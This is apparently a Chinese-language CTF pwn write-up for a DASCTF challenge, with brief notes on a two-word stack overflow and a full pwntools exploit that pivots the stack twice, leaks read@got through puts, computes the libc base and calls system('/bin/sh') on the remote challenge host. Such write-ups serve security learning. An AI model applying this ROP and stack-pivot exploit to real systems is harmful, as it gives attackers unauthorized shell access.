

![Pasted image 20260912191826.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260912191826.png>)

![Pasted image 20260912191841.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260912191841.png>)

能看到第一处输入没什么用，然后第二处输入可以栈溢出两个字，考虑栈迁移

用了两次栈迁移，第一次泄露got地址，第二次执行getshell



# exp

```python
from pwn import *

context.arch='amd64'
# context.arch='i386'
context.os='linux'
context.log_level='debug'

# p=process('./d')
e=ELF('./d')
libc=ELF('libc.so.6')

p=remote("0add856b081e9c06884a2b3d.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="0add856b081e9c06884a2b3d.tcp-ctf2.dasctf.com")
rdi=0x0000000000401333
ret=0x000000000040101a
leave_ret=0x00000000004012aa
main_addr=0x4011FB

p.recvuntil(b'your name:')
p.sendline(cyclic(5))
p.recvuntil(b'you: ')
v2_addr=int(p.recvuntil(b'more',drop=True),16)+0x8
print('v2 -> '+hex(v2_addr))

p.recvuntil(b'infomation plz:')
payload=p64(ret)+p64(rdi)+p64(e.got['read'])+p64(e.plt['puts'])+p64(main_addr)
payload=payload.ljust(0x50,b'\x00')
payload+=p64(v2_addr)+p64(leave_ret)
p.send(payload)
p.recvuntil(b"maybe I'll see you soon!\n")
read_got=u64(p.recv(6).ljust(8,b'\x00'))
print('read_got -> '+hex(read_got))

print(hex(libc.symbols['read']))
base=read_got-libc.symbols['read']
print('base ---> '+hex(base))

system_addr=base+libc.symbols['system']
binsh=base+next(libc.search(b'/bin/sh\x00'))

# gdb.attach(p)
p.recvuntil(b'your name:')
p.send(cyclic(0x8))

p.recvuntil(b'you: ')
v2_addr_2=int(p.recvuntil(b'more',drop=True),16)+0x8
print('v2 -> '+hex(v2_addr))

p.recvuntil(b'infomation plz:')
payload=p64(ret)+p64(ret)+p64(rdi)+p64(binsh)+p64(system_addr)
payload=payload.ljust(0x50,b'\x00')
payload+=p64(v2_addr_2)+p64(leave_ret)
p.send(payload)

p.interactive()

```